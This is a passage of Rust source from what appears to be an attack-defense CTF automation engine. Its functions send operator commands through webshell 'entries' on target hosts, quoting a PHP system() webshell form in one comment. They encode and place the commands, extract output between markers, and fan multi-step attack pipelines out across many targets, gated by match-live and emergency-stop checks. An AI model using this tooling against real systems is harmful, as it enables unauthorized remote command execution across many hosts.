    ) -> Result<serde_json::Value, String> {
        let p = self.require_data_dir()?;
        if self.estop.load(Ordering::SeqCst) {
            return Err("急停冻结中——先释放急停再执行".to_string());
        }
        self.ensure_match_live()?;
        let e = EntryStore::load(&p.entries_dir(), entry_id)?
            .ok_or_else(|| format!("入口不存在: {entry_id}"))?;
        let x = e.exec.as_ref().ok_or_else(|| {
            format!("入口 {entry_id} 未声明执行通道（exec 段缺席）——先经 entry_update 配置")
        })?;
        x.validate().map_err(|er| format!("exec 声明非法: {er}"))?;
        let cmd = cmd.trim();
        if cmd.is_empty() {
            return Err("cmd 不能为空".to_string());
        }
        if cmd.chars().count() > EXEC_CMD_CHARS_CAP {
            return Err(format!("cmd 超帽（≤{EXEC_CMD_CHARS_CAP} 字符）"));
        }
        if x.place == crate::model::entry_exec_place::HEADER
            && (cmd.contains('\r') || cmd.contains('\n'))
        {
            return Err("header 落位命令不能含换行（HTTP 头值单行语义）".to_string());
        }
        // 编码：raw 原样 / base64 标准字母表。
        use base64::Engine as _;
        let enc = match x.encode.as_str() {
            crate::model::entry_exec_encode::RAW => cmd.to_string(),
            _ => base64::engine::general_purpose::STANDARD.encode(cmd.as_bytes()),
        };
        // URL 渲染：{cmd} 占位符直替（值按声明编码后 percent-encode——query
        // 语义正确性）；无占位符且 place=query → 追加 `param=值`。
        let mut eff_url = e.url.clone();
        if eff_url.contains("{cmd}") {
            eff_url = eff_url.replace("{cmd}", &percent_encode(&enc));
        } else if x.place == crate::model::entry_exec_place::QUERY {
            let sep = if eff_url.contains('?') { '&' } else { '?' };
            eff_url.push_str(&format!("{sep}{}={}", x.param, percent_encode(&enc)));
        }
        // 头渲染：入口头 + Cookie 续会话 + header 落位。
        let mut eff_headers = e.headers.clone();
        if let Some(cks) = cookies
            && !cks.is_empty()
        {
            let jar: Vec<String> = cks.iter().map(|(k, v)| format!("{k}={v}")).collect();
            eff_headers.insert("Cookie".to_string(), jar.join("; "));
        }
        if x.place == crate::model::entry_exec_place::HEADER {
            eff_headers.insert(x.param.clone(), enc.clone());
        }
        // 体渲染：{cmd} 占位符直替；无占位符且 place=body → 整替（
        // `<?php system($_POST[1]);?>` 形态的裸命令体）；其余 place 保持
        // 入口原体（query/header 落位时模板体照发）。
        let eff_body: Option<String> = if e.body_template.contains("{cmd}") {
            Some(e.body_template.replace("{cmd}", &enc))
        } else if x.place == crate::model::entry_exec_place::BODY {
            Some(enc.clone())
        } else if e.body_template.is_empty() {
            None
        } else {
            Some(e.body_template.clone())
        };
        let total_ms = timeout_secs
            .unwrap_or(EXEC_DEFAULT_TIMEOUT_SECS)
            .clamp(1, 60)
            * 1000;
        let r = http_client::execute(
            &e.method,
            &eff_url,
            &eff_headers,
            eff_body.as_deref(),
            http_client::CONNECT_TIMEOUT_MS,
            total_ms,
        )?;
        // 输出切取：双 marker 配对在场 → 前缀后起、后缀前止；marker 未命中
        // = 诚实注记 + 全 body（不猜切取位置）。空串 marker 视同缺席（
        // `find("")` 恒命中 0 会把全输出切成空——真实入口有声明无 marker
        // 形态，如裸回显 JSP）。
        let (mut output, mut note) = (r.body.clone(), None::<String>);
        let pre = x.out_prefix.as_deref().filter(|s| !s.is_empty());
        let suf = x.out_suffix.as_deref().filter(|s| !s.is_empty());
        if let (Some(pre), Some(suf)) = (pre, suf) {
            match r.body.find(pre) {
                Some(i) => {
                    let after = &r.body[i + pre.len()..];
                    output = match after.find(suf) {
                        Some(j) => after[..j].to_string(),
                        None => {
                            note = Some("输出止 marker 未命中——返回前缀后全段".to_string());
                            after.to_string()
                        }
                    };
                }
                None => {
                    note = Some("输出起 marker 未命中——返回全 body".to_string());
                }
            }
        }
        output = output.trim().to_string();
        let out_trunc = output.chars().count() > HTTP_BODY_PREVIEW_CHARS_CAP;
        let out_preview: String = output.chars().take(HTTP_BODY_PREVIEW_CHARS_CAP).collect();
        let mut out = serde_json::json!({
            "code": r.code,
            "output": out_preview,
            "output_truncated": out_trunc,
            "latency_ms": r.latency_ms,
        });
        if let Some(n) = note {
            out["note"] = serde_json::json!(n);
        }
        Ok(out)
    }

    /// 入口注记/认领（entry_note 臂）：注记追加史（单条 ≤200 字符、史 ≤50
    /// 条）；claim=true 认领（单向——认领语义不回退，接手重申即可）。
    /// 注记空且不认领 = 无操作调用诚实拒。
    pub fn entry_note(
        &self,
        entry_id: &str,
        note: &str,
        claim: bool,
    ) -> Result<serde_json::Value, String> {
        let p = self.require_data_dir()?;
        if note.trim().is_empty() && !claim {
            return Err("note 与 claim 至少给一个（无操作调用拒绝）".to_string());
        }
        let mut e = EntryStore::load(&p.entries_dir(), entry_id)?
            .ok_or_else(|| format!("入口不存在: {entry_id}"))?;
        if !note.trim().is_empty() {
            let n = Self::check_entry_text("note", note, ENTRY_NOTE_CHARS_CAP)?;
            e.notes.push(n);
            if e.notes.len() > ENTRY_NOTES_CAP {
                e.notes.remove(0); // 触帽裁最旧（注记史是滚动便签不是档案）
            }
        }
        if claim {
            e.claimed = true;
        }
        e.updated_ms = now_ms();
        EntryStore::save(&p.entries_dir(), &e)?;
        serde_json::to_value(&e).map_err(|e| format!("入口投影失败: {e}"))
    }

    /// 删除入口（entry_delete 臂）：硬删（工作产物簿记——清单句柄可随时
    /// 重建，语义对齐「删除」措辞；缺席诚实拒不幂等假成功）。
    pub fn entry_delete(&self, entry_id: &str) -> Result<serde_json::Value, String> {
        let p = self.require_data_dir()?;
        EntryStore::load(&p.entries_dir(), entry_id)?
            .ok_or_else(|| format!("入口不存在: {entry_id}"))?;
        EntryStore::delete(&p.entries_dir(), entry_id)?;
        Ok(serde_json::json!({ "entry_id": entry_id, "deleted": true }))
    }

    // ------------------------------------------------------------------
    // 动作全集（批次三 A——act_* 臂：动作即数据文件，引擎零动作假设）
    // ------------------------------------------------------------------

    /// 动作装载（`<config>/actions/*.json`，文件名字典序）。坏文件进
    /// errors 诚实列——不炸全场也不静默（动作面必须看得见坏数据）；
    /// 目录缺席 = 零动作（种子包未部署，不是错误态）。
    fn load_actions(&self) -> Result<(Vec<ActionDef>, Vec<serde_json::Value>), String> {
        let dir = self.require_config_dir()?.join("actions");
        let Ok(rd) = std::fs::read_dir(&dir) else {
            return Ok((Vec::new(), Vec::new()));
        };
        let mut paths: Vec<std::path::PathBuf> = rd
            .filter_map(|e| e.ok())
            .map(|e| e.path())
            .filter(|p| p.extension().is_some_and(|x| x == "json"))
            .collect();
        paths.sort(); // read_dir 序是平台细节——显式排序
        let mut items = Vec::new();
        let mut errors = Vec::new();
        for f in paths {
            let name = f
                .file_name()
                .map(|n| n.to_string_lossy().into_owned())
                .unwrap_or_default();
            let raw = match std::fs::read_to_string(&f) {
                Ok(r) => r,
                Err(e) => {
                    errors.push(
                        serde_json::json!({ "file": name, "error": format!("读取失败: {e}") }),
                    );
                    continue;
                }
            };
            match serde_json::from_str::<ActionDef>(raw.trim_start_matches('\u{feff}'))
                .map_err(|e| format!("JSON 解析失败: {e}"))
                .and_then(|d| d.validate().map(|_| d))
            {
                Ok(d) => items.push(d),
                Err(e) => errors.push(serde_json::json!({ "file": name, "error": e })),
            }
        }
        Ok((items, errors))
    }

    /// 动作清单（act_list 臂）：全量投影 + 坏文件诚实列。
    pub fn action_list(&self) -> Result<serde_json::Value, String> {
        let (items, errors) = self.load_actions()?;
        let listed: Vec<serde_json::Value> = items.iter().map(|a| a.project()).collect();
        Ok(serde_json::json!({
            "count": listed.len(),
            "items": listed,
            "errors": errors,
        }))
    }

    /// 动作详情（act_get 臂）：单动作全量（步骤 args 是未渲染模板）。
    pub fn action_get(&self, action_id: &str) -> Result<serde_json::Value, String> {
        crate::native_plugin::validate_bare_name(action_id)
            .map_err(|e| format!("action_id 非法: {e}"))?;
        let (items, _) = self.load_actions()?;
        let a = items
            .iter()
            .find(|a| a.action_id == action_id)
            .ok_or_else(|| {
                format!("动作不存在: {action_id}（<config>/actions/ 缺此包或包损坏——act_list 的 errors 可见坏文件）")
            })?;
        serde_json::to_value(a).map_err(|e| format!("动作投影失败: {e}"))
    }

    /// 动作执行（act_run 臂）：装载动作 → 锚点/档案解析占位符 → 逐步执行
    /// （exec 步经 entry_exec 单发循环 / request 步直发）→ expect 后置条件
    /// 判定 → on_fail 语义 → 运行史落档。同步执行（≤32 步 × 每步超时帽 =
    /// 墙钟有界）；estop 每步前复查（停车即时生效，中止点诚实标注）。
    /// 目标锚点必在（打向谁必须明确）；档案缺席不炸动作（{flag_dir}/
    /// {round} 原样保留 + 注记）。
    #[allow(clippy::too_many_arguments)]
    pub fn action_run(
        &self,
        action_id: &str,
        entry_id: Option<&str>,
        target_id: Option<&str>,
        cmd: Option<&str>,
        timeout_secs: Option<u64>,
        vars: &BTreeMap<String, String>,
    ) -> Result<serde_json::Value, String> {
        let p = self.require_data_dir()?;
        if self.estop.load(Ordering::SeqCst) {
            return Err("急停冻结中——先释放急停再执行".to_string());
        }
        self.ensure_match_live()?;
        crate::native_plugin::validate_bare_name(action_id)
            .map_err(|e| format!("action_id 非法: {e}"))?;
        let (items, _) = self.load_actions()?;
        let def = items
            .into_iter()
            .find(|a| a.action_id == action_id)
            .ok_or_else(|| {
                format!(
                    "动作不存在: {action_id}（<config>/actions/ 缺此包——act_list 查看在场清单）"
                )
            })?;

        // 前置臂：exec 步需要入口；含 {cmd} 的 exec 步需要调用命令——
        // fail-loud 在第一步发出前（不半执行）。
        let has_exec = def
            .steps
            .iter()
            .any(|s| s.kind == crate::model::action_step_kind::EXEC);
        if has_exec && entry_id.is_none_or(|e| e.trim().is_empty()) {
            return Err("动作含 exec 步——entry_id 必填（经哪个入口执行）".to_string());
        }
        let cmd_clean = cmd.map(str::trim).filter(|c| !c.is_empty());
        let cmd_needed = def.steps.iter().any(|s| {
            s.kind == crate::model::action_step_kind::EXEC
                && s.args
                    .get("cmd")
                    .map(|t| t.contains("{cmd}"))
                    .unwrap_or(true)
        });
        if cmd_needed && cmd_clean.is_none() {
            return Err(
                "动作的 exec 步命令模板含 {cmd} 占位符——cmd 参数必填（要执行什么命令）".to_string(),
            );
        }

        // 目标锚点 + 占位符表（调用方 vars 先入，锚点解析值后盖——锚点是
        // 权威真相源）。
        let (tid, target) = self.resolve_target_anchor(target_id)?;
        let mut notes: Vec<String> = Vec::new();
        let cfg_dir = self.require_config_dir().ok();
        let profile = cfg_dir
            .map(ProfileRegistry::new)
            .and_then(|r| r.resolve(None).ok());
        if profile.is_none() {
            notes.push("无默认赛制档案——{flag_dir}/{round} 占位符原样保留".to_string());
        }
        let round = profile
            .as_ref()
            .and_then(|pf| pf.round.as_ref())
            .and_then(|r| r.current_round(now_ms()));
        let mut vars = vars.clone();
        vars.insert("target".to_string(), tid.clone());
        vars.insert("target_host".to_string(), target.host.clone());
        if let Some(eid) = entry_id {
            vars.insert("entry_id".to_string(), eid.trim().to_string());
        }
        if let Some(c) = cmd_clean {
            vars.insert("cmd".to_string(), c.to_string());
        }
        match profile.as_ref().and_then(|pf| pf.flag_dir_hint.clone()) {
            Some(fd) => {
                vars.insert("flag_dir".to_string(), fd);
            }
            None => notes
                .push("档案未声明 environment.得分物路径——{flag_dir} 占位符原样保留".to_string()),
        }
        if let Some(r) = round {
            vars.insert("round".to_string(), r.to_string());
        }

        // 逐步执行。
        let started = now_ms();
        let mut steps_out: Vec<ActionRunStep> = Vec::new();
        let mut ok = true;
        for s in &def.steps {
            if self.estop.load(Ordering::SeqCst) {
                steps_out.push(ActionRunStep {
                    step_id: s.step_id.clone(),
                    title: s.title.clone(),
                    kind: s.kind.clone(),
                    ok: false,
                    expect_ok: true,
                    code: None,
                    latency_ms: None,
                    output: String::new(),
                    output_truncated: false,
                    error: Some("急停触发——动作中止".to_string()),
                });
                ok = false;
                notes.push("estop 触发——本步未执行，后续步骤全部跳过".to_string());
                break;
            }
            let step = self.action_run_step(s, entry_id, timeout_secs, &vars);
            let step_ok = step.ok && step.expect_ok;
            if !step_ok {
                ok = false;
                if !step.expect_ok {
                    notes.push(format!(
                        "步骤 {} expect 未命中——按 on_fail={}",
                        s.step_id, s.on_fail
                    ));
                }
                if s.on_fail == crate::model::action_on_fail::ABORT {
                    // 失败步本体先落档（它执行过），只裁后续。
                    steps_out.push(step);
                    notes.push(format!(
                        "步骤 {} 失败——on_fail=abort，后续步骤跳过",
                        s.step_id
                    ));
                    break;
                }
            }
            steps_out.push(step);
        }
        let finished = now_ms();
        let run = ActionRun {
            schema_version: crate::model::ACTION_RUN_SCHEMA_VERSION,
            run_id: new_id("arun"),
            action_id: def.action_id.clone(),
            action_title: def.title.clone(),
            category: def.category.clone(),
            risk: def.risk.clone(),
            entry_id: entry_id.map(|e| e.trim().to_string()),
            target_id: Some(tid),
            started_ms: started,
            finished_ms: finished,
            ok,
            steps: steps_out,
        };
        ActionRunStore::save(&p.action_runs_dir(), &run)?;
        self.prune_action_runs(&p.action_runs_dir());
        let mut out = serde_json::to_value(&run).map_err(|e| format!("运行记录投影失败: {e}"))?;
        if !notes.is_empty() {
            out["notes"] = serde_json::json!(notes);
        }
        Ok(out)
    }

    /// 单步执行（exec 步复用 entry_exec 单发循环——渲染/编码/marker 切取
    /// 单一真相源；request 步直发）。expect 判定基于记录内输出（体读取
    /// 64KB 帽内——判定与落档同源，不吃两套口径）。
    fn action_run_step(
        &self,
        s: &crate::model::ActionStep,
        entry_id: Option<&str>,
        timeout_secs: Option<u64>,
        vars: &BTreeMap<String, String>,
    ) -> ActionRunStep {
        let mk = |ok: bool,
                  expect_ok: bool,
                  code: Option<u16>,
                  latency_ms: Option<u64>,
                  output: String,
                  error: Option<String>| ActionRunStep {
            step_id: s.step_id.clone(),
            title: s.title.clone(),
            kind: s.kind.clone(),
            ok,
            expect_ok,
            code,
            latency_ms,
            output_truncated: output.chars().count() > ACTION_STEP_OUTPUT_CAP,
            output: output.chars().take(ACTION_STEP_OUTPUT_CAP).collect(),
            error,
        };
        let bad = |error: String| mk(false, true, None, None, String::new(), Some(error));
        match s.kind.as_str() {
            crate::model::action_step_kind::EXEC => {
                let Some(eid) = entry_id else {
                    return bad("exec 步缺 entry_id".to_string());
                };
                let tmpl = s.args.get("cmd").map(String::as_str).unwrap_or("{cmd}");
                let rendered = crate::model::render_placeholders(tmpl, vars);
                if rendered.contains("{cmd}") && !vars.contains_key("cmd") {
                    return bad("exec 步命令模板含 {cmd} 占位符且调用未给 cmd".to_string());
                }
                match self.entry_exec(eid, &rendered, timeout_secs, None) {
                    Ok(v) => {
                        let output = v["output"].as_str().unwrap_or_default().to_string();
                        let expect_ok = s
                            .expect
                            .output_contains
                            .iter()
                            .all(|needle| output.contains(needle.as_str()));
                        let ok = v["code"].as_u64().is_none_or(|c| (100..600).contains(&c));
                        mk(
                            ok,
                            expect_ok,
                            v["code"].as_u64().map(|c| c as u16),
                            v["latency_ms"].as_u64(),
                            output,
                            v["note"].as_str().map(|n| n.to_string()),
                        )
                    }
                    Err(e) => bad(e),
                }
            }
            crate::model::action_step_kind::REQUEST => {
                match Self::step_request_execute(&s.args, vars, timeout_secs) {
                    Ok(r) => {
                        let expect_ok = s
                            .expect
                            .output_contains
                            .iter()
                            .all(|needle| r.body.contains(needle.as_str()));
                        mk(
                            true,
                            expect_ok,
                            Some(r.code),
                            Some(r.latency_ms),
                            r.body,
                            r.body_truncated.then(|| "响应体触读取帽截断".to_string()),
                        )
                    }
                    Err(e) => bad(e),
                }
            }
            other => bad(format!("未知步骤 kind: {other}")),
        }
    }

    /// 直发 HTTP 步执行（动作 request 步与流水线 request 步共用真相源——
    /// 占位符渲染 / 方法归一 / 多行头解析 / 超时阶梯 / execute 一套口径）。
    fn step_request_execute(
        args: &BTreeMap<String, String>,
        vars: &BTreeMap<String, String>,
        timeout_secs: Option<u64>,
    ) -> Result<crate::http_client::HttpResponse, String> {
        let url = crate::model::render_placeholders(
            args.get("url").map(String::as_str).unwrap_or_default(),
            vars,
        );
        let method = match args.get("method") {
            Some(m) => http_client::normalize_method(m)?,
            None => "GET".to_string(),
        };
        let mut headers = BTreeMap::new();
        if let Some(hl) = args.get("headers") {
            for line in crate::model::render_placeholders(hl, vars).lines() {
                let line = line.trim();
                if line.is_empty() {
                    continue;
                }
                let Some((k, v)) = line.split_once(':') else {
                    return Err(format!("headers 行缺少「Key: Value」冒号分隔: {line}"));
                };
                headers.insert(k.trim().to_string(), v.trim().to_string());
            }
        }
        let body = args
            .get("body")
            .map(|b| crate::model::render_placeholders(b, vars));
        let total_ms = args
            .get("timeout_secs")
            .and_then(|t| t.trim().parse::<u64>().ok())
            .or(timeout_secs)
            .unwrap_or(EXEC_DEFAULT_TIMEOUT_SECS)
            .clamp(1, 60)
            * 1000;
        http_client::execute(
            &method,
            url.trim(),
            &headers,
            body.as_deref(),
            http_client::CONNECT_TIMEOUT_MS,
            total_ms,
        )
    }

    /// 运行史清单（act_runs 臂）：帽内记录新在前投影 + 破损文件注记。
    pub fn action_runs(&self) -> Result<serde_json::Value, String> {
        let p = self.require_data_dir()?;
        let (items, notes) = ActionRunStore::list(&p.action_runs_dir());
        let listed: Vec<serde_json::Value> = items.iter().map(|r| r.project()).collect();
        Ok(serde_json::json!({
            "count": listed.len(),
            "items": listed,
            "notes": notes,
        }))
    }

    /// 单条运行史详情（act_run_get 臂）。
    pub fn action_run_get(&self, run_id: &str) -> Result<serde_json::Value, String> {
        let p = self.require_data_dir()?;
        let r = ActionRunStore::load(&p.action_runs_dir(), run_id)?
            .ok_or_else(|| format!("运行记录不存在: {run_id}"))?;
        serde_json::to_value(&r).map_err(|e| format!("运行记录投影失败: {e}"))
    }

    /// 运行史帽裁（>帽删最旧——started_ms 升序尾段）。
    fn prune_action_runs(&self, dir: &std::path::Path) {
        let (runs, _) = ActionRunStore::list(dir);
        if runs.len() <= ACTION_RUNS_CAP {
            return;
        }
        for r in runs.iter().skip(ACTION_RUNS_CAP) {
            let _ = std::fs::remove_file(dir.join(format!("{}.json", r.run_id)));
        }
    }

    // ------------------------------------------------------------------
    // 流水线攻击引擎（批次三 B——契约数据文件 + 扇出 + 运行实例控制）
    // ------------------------------------------------------------------

    /// 契约装载（`<config>/pipes/*.json`，文件名字典序）。坏文件进 errors
    /// 诚实列（与动作面同规——编排面必须看得见坏数据）；目录缺席 = 零契约。
    fn load_pipes(&self) -> Result<(Vec<PipeDef>, Vec<serde_json::Value>), String> {
        let dir = self.require_config_dir()?.join("pipes");
        let Ok(rd) = std::fs::read_dir(&dir) else {
            return Ok((Vec::new(), Vec::new()));
        };
        let mut paths: Vec<std::path::PathBuf> = rd
            .filter_map(|e| e.ok())
            .map(|e| e.path())
            .filter(|p| p.extension().is_some_and(|x| x == "json"))
            .collect();
        paths.sort(); // read_dir 序是平台细节——显式排序
        let mut items = Vec::new();
        let mut errors = Vec::new();
        for f in paths {
            let name = f
                .file_name()
                .map(|n| n.to_string_lossy().into_owned())
                .unwrap_or_default();
            let raw = match std::fs::read_to_string(&f) {
                Ok(r) => r,
                Err(e) => {
                    errors.push(
                        serde_json::json!({ "file": name, "error": format!("读取失败: {e}") }),
                    );
                    continue;
                }
            };
            match serde_json::from_str::<PipeDef>(raw.trim_start_matches('\u{feff}'))
                .map_err(|e| format!("JSON 解析失败: {e}"))
                .and_then(|d| d.validate().map(|_| d))
            {
                Ok(d) => items.push(d),
                Err(e) => errors.push(serde_json::json!({ "file": name, "error": e })),
            }
        }
        Ok((items, errors))
    }

    /// 契约清单（pipe_list 臂）：全量投影 + 坏文件诚实列。
    pub fn pipe_list(&self) -> Result<serde_json::Value, String> {
        let (items, errors) = self.load_pipes()?;
        let listed: Vec<serde_json::Value> = items.iter().map(|p| p.project()).collect();
        Ok(serde_json::json!({
            "count": listed.len(),
            "items": listed,
            "errors": errors,
        }))
    }

    /// 契约详情（pipe_get 臂）：单契约全量（步骤 args 是未渲染模板）。
    pub fn pipe_get(&self, pipe_id: &str) -> Result<serde_json::Value, String> {
        crate::native_plugin::validate_bare_name(pipe_id)
            .map_err(|e| format!("pipe_id 非法: {e}"))?;
        let (items, _) = self.load_pipes()?;
        let p = items.iter().find(|p| p.pipe_id == pipe_id).ok_or_else(|| {
            format!(
                "契约不存在: {pipe_id}（<config>/pipes/ 缺此文件——pipe_list 查看在场清单与坏文件）"
            )
        })?;
        serde_json::to_value(p).map_err(|e| format!("契约投影失败: {e}"))
    }

    /// 契约保存（pipe_save 臂）：**保存即校验**——validate 全查（schema/
    /// kind/降级语法/占位符拼写）非法拒存；合法写透 `<config>/pipes/
    /// <pipe_id>.json`（手编面与工具面同目录同 schema——pipe_list 即见）。
    pub fn pipe_save(&self, def: PipeDef) -> Result<serde_json::Value, String> {
        def.validate()?;
        let dir = self.require_config_dir()?.join("pipes");
        std::fs::create_dir_all(&dir).map_err(|e| format!("契约目录创建失败: {e}"))?;
        let path = dir.join(format!("{}.json", def.pipe_id));
        let raw = serde_json::to_string_pretty(&def).map_err(|e| format!("契约序列化失败: {e}"))?;
        std::fs::write(&path, raw).map_err(|e| format!("契约写入失败: {e}"))?;
        Ok(serde_json::json!({
            "saved": true,
            "path": path.display().to_string(),
            "pipe": def.project(),
        }))
    }

    /// 流水线发起（pipe_run 臂）：**扇出 = 契约 × 目标清单**——每目标一个
    /// 运行实例（独立线程步进 + 独立取消句柄），占位符按目标锚点注入目标
    /// 上下文。前置臂 fail-loud 在任何线程发出前（不半执行）：script/harvest
    /// 步诚实拒（批次 D/E 接线）/ exec 步入口对齐 / {cmd} 契约要命令 /
    /// 目标清单非空且≤帽 / 目标与入口逐一实存。运行实例落档写透（每步一
    /// 存——运行中可读进度）；estop/取消旗标步进间检查。
    #[allow(clippy::too_many_arguments)]
    pub fn pipe_run(
        self: &Arc<Self>,
        pipe_id: &str,
        target_ids: &[String],
        entry_ids: &[String],
        entry_id: Option<&str>,
        cmd: Option<&str>,
        timeout_secs: Option<u64>,
        vars: &BTreeMap<String, String>,
        allow_takeover: bool,
    ) -> Result<serde_json::Value, String> {
        let p = self.require_data_dir()?;
        if self.estop.load(Ordering::SeqCst) {
            return Err("急停冻结中——先释放急停再发起流水线".to_string());
        }
        self.ensure_match_live()?;
        crate::native_plugin::validate_bare_name(pipe_id)
            .map_err(|e| format!("pipe_id 非法: {e}"))?;
        let (items, _) = self.load_pipes()?;
        let def = items
            .into_iter()
            .find(|p| p.pipe_id == pipe_id)
            .ok_or_else(|| {
                format!("契约不存在: {pipe_id}（<config>/pipes/ 缺此文件——pipe_list 查看在场清单）")
            })?;

        // 前置臂：未接线步型诚实拒（契约可声明、执行臂批次 E 落地——script
        // 已接线批次 D，本批只剩 harvest）。
        let pending: Vec<&PipeStep> = def
            .steps
            .iter()
            .filter(|s| s.kind == crate::model::pipe_step_kind::HARVEST)
            .collect();
        if !pending.is_empty() {
            let names: Vec<String> = pending
                .iter()
                .map(|s| format!("{}（{}）", s.step_id, s.kind))
                .collect();
            return Err(format!(
                "契约含未接线步型: {}——harvest 批次 E（缴获收割）落地；本批 exec/request/script 三型可执行",
                names.join("、")
            ));
        }
        // 载荷分发占位符前置闸：{payload_base}/{payload_token} 是活性事实
        //（分发 URL），服务未启用 = 渲染出指向不存在的假 URL——前置诚实拒。
        let uses_payload = def.steps.iter().any(|s| {
            s.args
                .values()
                .any(|v| v.contains("{payload_base}") || v.contains("{payload_token}"))
        });
        if uses_payload {
            let serving = self
                .payload_state_cached()
                .ok()
                .flatten()
                .is_some_and(|s| s.enabled);
            if !serving {
                return Err(
                    "契约引用 {payload_base}/{payload_token} 但载荷分发服务未启用——先 payload_serve 再发起"
                        .to_string(),
                );
            }
        }

        // 扇出清单：目标非空 + 帽。
        if target_ids.is_empty() {
            return Err("目标清单空——扇出至少一个目标（target_ids 或 target_id）".to_string());
        }
        if target_ids.len() > PIPE_FANOUT_CAP {
            return Err(format!(
                "扇出超帽（≤{PIPE_FANOUT_CAP} 目标，现 {}）——大批量拆批发",
                target_ids.len()
            ));
        }
        let has_exec = def
            .steps
            .iter()
            .any(|s| s.kind == crate::model::pipe_step_kind::EXEC);
        // exec 步入口对齐：entry_ids 平行表（长度 = 目标数）或单值 entry_id
        // 二选一；都没有 = 诚实拒。
        let per_entry: Vec<Option<String>> = if !has_exec {
            target_ids.iter().map(|_| None).collect()
        } else if !entry_ids.is_empty() {
            if entry_ids.len() != target_ids.len() {
                return Err(format!(
                    "entry_ids 与 target_ids 必须一一对应（现 {} 对 {}）",
                    entry_ids.len(),
                    target_ids.len()
                ));
            }
            entry_ids
                .iter()
                .map(|e| Some(e.trim().to_string()))
                .collect()
        } else if let Some(e) = entry_id.map(str::trim).filter(|e| !e.is_empty()) {
            target_ids.iter().map(|_| Some(e.to_string())).collect()
        } else {
            return Err(
                "契约含 exec 步——entry_ids（与目标一一对应）或 entry_id（全目标共用）必填"
                    .to_string(),
            );
        };
        let cmd_clean = cmd.map(str::trim).filter(|c| !c.is_empty());
        let cmd_needed = def.steps.iter().any(|s| {
            s.kind == crate::model::pipe_step_kind::EXEC
                && s.args
                    .get("cmd")
                    .map(|t| t.contains("{cmd}"))
                    .unwrap_or(true)
        });
        if cmd_needed && cmd_clean.is_none() {
            return Err(
                "契约的 exec 步命令模板含 {cmd} 占位符——cmd 参数必填（要执行什么命令）".to_string(),
            );
        }

        // 目标与入口逐一实存（fail-loud 在任何线程发出前）。
        for (i, tid) in target_ids.iter().enumerate() {
            self.resolve_target_anchor(Some(tid))?;
            if let Some(eid) = &per_entry[i] {
                let e = crate::store::EntryStore::load(&p.entries_dir(), eid)?
                    .ok_or_else(|| format!("入口不存在: {eid}（目标 {tid} 的对位入口）"))?;
                if e.exec.is_none() {
                    return Err(format!(
                        "入口 {eid} 未声明执行通道（exec 段缺席）——先经 entry_update 配置"
                    ));
                }
            }
        }

        // 每目标一个运行实例：落档 + 注册取消句柄 + 起线程。
        let mut dispatched = Vec::new();
        let mut spawn_failed = Vec::new();
        for (i, tid) in target_ids.iter().enumerate() {
            let run = PipeRun {
                schema_version: crate::model::PIPE_RUN_SCHEMA_VERSION,
                run_id: new_id("prun"),
                pipe_id: def.pipe_id.clone(),
                pipe_title: def.title.clone(),
                risk: def.risk.clone(),
                status: crate::model::pipe_run_status::RUNNING.to_string(),
                entry_id: per_entry[i].clone(),
                target_id: Some(tid.clone()),
                steps_total: def.steps.len() as u32,
                started_ms: now_ms(),
                finished_ms: None,
                ok: false,
                steps: Vec::new(),
                notes: Vec::new(),
            };
            PipeRunStore::save(&p.pipe_runs_dir(), &run)?;
            let cancel = Arc::new(AtomicBool::new(false));
            let run_id = run.run_id.clone();
            self.pipe_active
                .lock()
                .insert(run_id.clone(), cancel.clone());
            // 逐迭代克隆 owned 值进线程（move 闭包按值捕获——def/per_entry/
            // vars 不能被首轮搬走；cmd 的 &str 借用不能跨 'static）。
            let def_owned = def.clone();
            let entry_owned = per_entry[i].clone();
            let cmd_owned = cmd_clean.map(str::to_string);
            let vars_owned = vars.clone();
            let engine = Arc::clone(self);
            let spawned = std::thread::Builder::new()
                .name(format!("gouchen-pipe-{run_id}"))
                .spawn(move || {
                    engine.pipe_worker(
                        run,
                        def_owned,
                        entry_owned,
                        cmd_owned,
                        timeout_secs,
                        vars_owned,
                        cancel,
                        allow_takeover,
                    );
                });
            match spawned {
                Ok(_) => dispatched.push(serde_json::json!({
                    "run_id": run_id,
                    "target_id": tid,
                    "entry_id": per_entry[i],
                })),
                Err(e) => {
                    // 线程起不来：摘句柄 + 实例落档终态（诚实报，不假成功）。
                    self.pipe_active.lock().remove(&run_id);
                    if let Ok(Some(mut r)) = PipeRunStore::load(&p.pipe_runs_dir(), &run_id) {
                        r.status = crate::model::pipe_run_status::FAILED.to_string();
                        r.finished_ms = Some(now_ms());
                        r.notes.push(format!("线程启动失败: {e}"));
                        let _ = PipeRunStore::save(&p.pipe_runs_dir(), &r);
                    }
                    spawn_failed.push(tid.clone());
                }
            }
        }
        if dispatched.is_empty() {
            return Err(format!(
                "全部扇出实例线程启动失败: {}",
                spawn_failed.join("、")
            ));
        }
        let mut out = serde_json::json!({
            "dispatched": dispatched.len(),
            "runs": dispatched,
        });
        if !spawn_failed.is_empty() {
            out["spawn_failed"] = serde_json::json!(spawn_failed);
            out["note"] = serde_json::json!("部分实例线程启动失败——诚实列出，其余目标照常步进");
        }
        Ok(out)
    }

    /// 流水线 worker（独立线程）：逐目标步进——estop/取消/赛后闸步进间
    /// 检查；声明降级链 v2 逐臂消费（重试 → 备用端点 → 备用方式 AI 代班，
    /// §2.4 穷尽判据 = 声明臂序列全跑完）；on_fail 语义；每步完成写透落档
    /// （运行中可读进度）；终态收口摘取消句柄。
    /// 参数面 = 实例+契约+入口/命令/超时+调用方变量+取消句柄+代班授权，
    /// 宽度是扇出 worker 的固有形态（线程闭包按值捕获），非可归并坏味道。
    #[allow(clippy::too_many_arguments)]
    fn pipe_worker(
        self: &Arc<Self>,
        mut run: PipeRun,
        def: PipeDef,
        entry_id: Option<String>,
        cmd: Option<String>,
        timeout_secs: Option<u64>,
        caller_vars: BTreeMap<String, String>,
        cancel: Arc<AtomicBool>,
        allow_takeover: bool,
    ) {
        let run_id = run.run_id.clone();
        let dir = self
            .data_dir
            .as_ref()
            .map(|d| StorePaths::new(d).pipe_runs_dir());
        let save = |r: &PipeRun| {
            if let Some(d) = &dir {
                let _ = PipeRunStore::save(d, r);
            }
        };
        // 目标锚点 + 占位符表（调用方 vars 先入，锚点解析值后盖——锚点是
        // 权威真相源；与 action_run 同规）。
        let mut notes: Vec<String> = Vec::new();
        let anchor = run
            .target_id
            .as_deref()
            .and_then(|tid| self.resolve_target_anchor(Some(tid)).ok());
        let Some((_, target)) = anchor else {
            run.status = crate::model::pipe_run_status::FAILED.to_string();
            run.finished_ms = Some(now_ms());
            run.notes.push("目标锚点解析失败——实例终止".to_string());
            save(&run);
